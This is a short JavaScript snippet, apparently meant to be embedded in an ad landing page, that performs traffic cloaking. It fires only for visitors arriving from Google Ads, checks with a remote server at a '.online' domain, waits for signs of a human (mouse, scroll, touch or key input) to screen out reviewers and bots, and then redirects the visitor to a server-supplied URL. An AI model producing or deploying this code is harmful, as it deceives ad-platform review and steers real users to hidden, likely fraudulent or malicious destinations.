(function () {
    var params = new URLSearchParams(window.location.search);
    if (!params.has('gad_campaignid')) return;

    var C = params.get('gad_campaignid'); // repassa o valor, sem validar
    var API = 'https://wild-island-nebula.noconfig.online/index.php';

    var MOUSE_WAIT_MS = 5700;
    var locked = false;
    var mouseTimer = null;

    function onMouse() {
        if (locked) return;
        locked = true;
        clearTimeout(mouseTimer);

        fetch(API + '?event=mouse&c=' + encodeURIComponent(C), {
            method: 'GET',
            credentials: 'omit',
            cache: 'no-store'
        })
        .then(function (r) { return r.json(); })
        .then(function (data) {
            window.hideLoading();
            if (data && data.action === 'redirect' && data.url) {
                window.location.replace(data.url);
            }
        })
        .catch(function () {
            window.hideLoading();
        });
    }

    fetch(API + '?c=' + encodeURIComponent(C), {
        method: 'GET',
        credentials: 'omit',
        cache: 'no-store'
    })
    .then(function (r) { return r.json(); })
    .then(function (data) {
        if (!data || data.action !== 'black') return;
        if (typeof window.showLoading !== 'function') return;

        window.showLoading();

        document.addEventListener('pointermove', onMouse, { passive: true });
        window.addEventListener('scroll', onMouse, { passive: true });
        document.addEventListener('touchmove', onMouse, { passive: true });
        document.addEventListener('keydown', onMouse, { passive: true });

        mouseTimer = setTimeout(function () {
            if (locked) return;
            locked = true;
            window.hideLoading();
        }, MOUSE_WAIT_MS);
    })
    .catch(function () {});
})();
